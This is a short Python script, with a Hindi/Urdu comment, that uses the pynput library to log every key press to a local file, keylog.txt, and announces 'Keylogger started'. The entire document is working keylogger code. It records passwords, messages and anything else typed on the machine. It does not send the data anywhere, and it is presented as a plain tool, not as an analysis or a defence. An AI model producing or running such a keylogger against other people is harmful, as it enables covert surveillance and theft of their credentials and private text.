from pynput.keyboard import Listener

# Yeh function har key press ko record karega
def on_press(key):
    with open("keylog.txt", "a") as log_file:
        log_file.write(str(key) + "\n")

print("Keylogger started... (Press Ctrl+C to stop)")
with Listener(on_press=on_press) as listener:
    listener.join()
